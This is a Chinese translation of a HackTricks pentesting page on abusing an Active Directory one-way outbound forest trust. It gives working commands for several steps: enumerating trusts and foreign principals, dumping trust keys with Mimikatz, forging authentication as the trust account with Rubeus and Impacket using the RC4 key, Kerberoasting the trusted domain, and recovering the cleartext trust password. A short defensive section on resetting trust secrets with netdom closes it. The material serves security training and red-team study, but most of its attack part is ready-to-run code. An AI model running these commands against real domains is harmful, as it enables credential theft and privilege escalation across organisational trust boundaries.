# <span class="translation-source-anchor" id="external-forest-domain---one-way-outbound"></span>外部林域——单向（出站）

{{#include ../../banners/hacktricks-training.md}}

在此情境中，**你的域**正将某些**权限**授予来自**其他域/林**的主体，表示**信任**这些主体。

## <span class="translation-source-anchor" id="enumeration"></span>枚举

### <span class="translation-source-anchor" id="outbound-trust"></span>出站信任

```bash
# Notice Outbound trust
Get-DomainTrust
SourceName      : root.local
TargetName      : ext.local
TrustType       : WINDOWS_ACTIVE_DIRECTORY
TrustAttributes : FOREST_TRANSITIVE
TrustDirection  : Outbound
WhenCreated     : 2/19/2021 10:15:24 PM
WhenChanged     : 2/19/2021 10:15:24 PM

# Lets find the current domain group giving permissions to the external domain
Get-DomainForeignGroupMember
GroupDomain             : root.local
GroupName               : External Users
GroupDistinguishedName  : CN=External Users,CN=Users,DC=DOMAIN,DC=LOCAL
MemberDomain            : root.io
MemberName              : S-1-5-21-1028541967-2937615241-1935644758-1115
MemberDistinguishedName : CN=S-1-5-21-1028541967-2937615241-1935644758-1115,CN=ForeignSecurityPrincipals,DC=DOMAIN,DC=LOCAL
## Note how the members aren't from the current domain (ConvertFrom-SID won't work)
```

如果你可以使用 AD 模块，也要直接检查**受信任域对象 (TDO)**。这样可以取得原始的、由 LDAP 支持的信任数据；之后你需要依据这些数据判断，较简单的路径是**滥用 FSP/组**还是**滥用信任账户**：

```powershell
# Enumerate the TDO created for the foreign forest/domain
Get-ADObject -LDAPFilter '(objectClass=trustedDomain)' -SearchBase "CN=System,$((Get-ADDomain).DistinguishedName)" -Properties trustDirection,trustType,trustAttributes,flatName,securityIdentifier,whenCreated,whenChanged |
  Select Name,flatName,trustDirection,trustType,trustAttributes,securityIdentifier,whenCreated,whenChanged

# Fast trust hygiene check from the outbound side
Get-ADTrust -Identity ext.local -Properties ForestTransitive,SelectiveAuthentication,SIDFilteringQuarantined,SIDFilteringForestAware,TGTDelegation
```

你还应枚举来自`CN=ForeignSecurityPrincipals`的外部主体实际被授予了哪些访问权限。常见的突破口包括：

- 在当前域中的服务器/DC 上拥有**本地管理员**权限
- 属于拥有针对用户/计算机/GPO 的 ACL 的**自定义域组**
- 拥有修改**计算机对象**的权限；如果信任配置允许，之后便可利用[RBCD](resource-based-constrained-delegation.md)

## <span class="translation-source-anchor" id="trust-account-attack"></span>信任账户攻击

当域/林 **B** 与域/林 **A** 之间建立单向信任（**B 信任 A**）时， 会在 **A** 中为 **B** 创建一个**信任账户**。从 **A** 的出站信任角度来看，这一点很有用：如果你之后攻陷了 **B**（信任方），就可以在那里转储信任密钥，并以 `B$` 的身份向 **A** 进行身份验证。<sup>[[1]](#references)</sup>

这里需要理解的关键是，可以使用以下方法从**信任方**域中的域控制器提取该信任账户的密码和 Kerberos 凭据：<sup>[[1]](#references)</sup>

```bash
Invoke-Mimikatz -Command '"lsadump::trust /patch"' -ComputerName dc.my.domain.local
```

之所以可行，是因为在**受信任**域中创建的信任账户是一个已启用的主体，最终会在那里获得普通域用户的基本权限。这通常足以开始枚举 LDAP、请求票据，并找到下一条提权路径。<sup>[[1]](#references)</sup>

在`ext.local`是**信任方**、而`root.local`是**受信任方**的情境中，会在`root.local`中创建一个名为`EXT$`的用户账户。从`ext.local`转储信任密钥后，可以获得凭据，用于以`root.local\EXT$`的身份向`root.local`进行身份验证：<sup>[[1]](#references)</sup>

```bash
lsadump::trust /patch
```

接下来，使用提取的**RC4**密钥，在`root.local`中以`root.local\EXT$`的身份进行身份验证：<sup>[[1]](#references)</sup>

```bash
.\Rubeus.exe asktgt /user:EXT$ /domain:root.local /rc4:<RC4> /dc:dc.root.local /ptt
```

然后以该主体身份枚举受信任域，例如对`root.local`中的高价值 SPN 执行 Kerberoasting：<sup>[[1]](#references)</sup>

```bash
.\Rubeus.exe kerberoast /user:svc_sql /domain:root.local /dc:dc.root.local
```

### <span class="translation-source-anchor" id="from-linux"></span>在 Linux 上

如果你恢复了信任账户的**RC4**密钥，也可以在 Linux 上使用 Impacket 采用同样的方法：

```bash
python getTGT.py -dc-ip dc.root.local root.local/EXT\$ -hashes :<RC4>
export KRB5CCNAME=EXT\$.ccache

# Kerberoast from the trusted domain as the trust account
GetUserSPNs.py -request -k -no-pass -dc-ip dc.root.local root.local/EXT\$ -outputfile root_spns.kerberoast

# Or reduce noise and request only one user
GetUserSPNs.py -request-user svc_sql -k -no-pass -dc-ip dc.root.local root.local/EXT\$
```

如果不接受**RC4**，则改用恢复的**明文密码**（或派生出的 **AES** 密钥），并从这个立足点沿用常见的[Over-Pass-the-Hash / Pass-the-Key](over-pass-the-hash-pass-the-key.md)和[Kerberoast](kerberoast.md)工作流程。

### <span class="translation-source-anchor" id="key-material-gotchas"></span>密钥材料注意事项

不要混淆**信任密钥**和**信任账户凭据**：<sup>[[1]](#references)</sup>

- 在单向信任中，双方都会存储一个 **TDO**，但实际的 **`EXT$` 用户帐户只存在于受信任域**。
- 当前信任帐户密码会反映在 TDO 信任机密中（`NewPassword` / 当前信任密钥）。
- **RC4** 信任密钥是最容易重复用于以信任帐户身份执行 `asktgt` 的凭据；在默认配置中，它通常是可用的加密类型，因为信任帐户的 `msDS-SupportedEncryptionTypes` 往往为空。
- 如果你考虑使用 **AES 信任密钥**，请记住，它们不能与信任帐户的 AES 密钥互换，因为二者的盐值不同。

因此，对于本页介绍的技术，最好使用转储出的 **RC4** 材料或恢复出的 **明文**密码。<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="gathering-cleartext-trust-password"></span>获取明文信任密码

在前面的流程中，使用的是信任哈希，而不是**明文密码**（它也会被 **mimikatz 转储**）。<sup>[[1]](#references)</sup>

可以将 mimikatz 输出中的 \[ CLEAR ] 从十六进制转换，并移除空字节 `\x00`，从而获取明文密码：<sup>[[1]](#references)</sup>

![信任帐户攻击 - 获取明文信任密码：将 mimikatz 输出中的 ( CLEAR ) 从十六进制转换并移除空字节，即可获取明文密码……](<../../images/image (938).png>)

有时，创建信任关系时，用户必须为该信任手动输入密码。在此演示中，密钥就是原始信任密码，因此可读。随着密钥轮换（默认每 30 天一次），明文通常会变得不可读，但在技术上仍然可用。<sup>[[1]](#references)</sup>

可以使用明文密码以信任帐户身份进行常规身份验证，作为使用该信任帐户的 Kerberos 密钥请求 TGT 的替代方式。此处从 `ext.local` 查询 `root.local`，查找 `Domain Admins` 的成员：<sup>[[1]](#references)</sup>

![信任帐户攻击 - 获取明文信任密码：可以使用明文密码以信任帐户身份进行常规身份验证，作为请求 TGT 的替代方式……](<../../images/image (792).png>)

### <span class="translation-source-anchor" id="practical-limitations"></span>实际限制

> [!WARNING]
> 信任帐户是较难处理的主体。交互式登录（如 **RUNAS / 控制台 / RDP**）并非此处的常见方式，而且 **NTLM** 身份验证尝试可能会因 `STATUS_NOLOGON_INTERDOMAIN_TRUST_ACCOUNT` 而失败。应改用 **Kerberos 网络登录**（`asktgt`、LDAP、CIFS、Kerberoast）。<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="persistence--cleanup-note"></span>持久化 / 清理说明

如果防御者发现受信任域已遭入侵，应使用 `netdom trust ... /resetOneSide ...` 在**双方**轮换信任机密。从操作人员的角度看，这一点很重要：**手动重置会立即使旧信任材料失效**，而常规信任密码轮换会在轮换期间保留当前值和先前值。<sup>[[2]](#references)</sup>

```bash
# Run once from the trusted side
netdom trust root.local /domain:ext.local /resetOneSide /passwordT:<NEWPASS> /userO:administrator /passwordO:*

# Run once from the trusting side
netdom trust ext.local /domain:root.local /resetOneSide /passwordT:<NEWPASS> /userO:administrator /passwordO:*
```

## <span class="translation-source-anchor" id="references"></span>参考资料

- [1] [SID 筛选器能否作为域之间的安全边界？（第 7 部分）——信任帐户攻击——从信任方向到受信任方向](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-7)
- [2] [AD 林恢复——重置信任密码](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/manage/forest-recovery-guide/ad-forest-recovery-reset-trust)

{{#include ../../banners/hacktricks-training.md}}
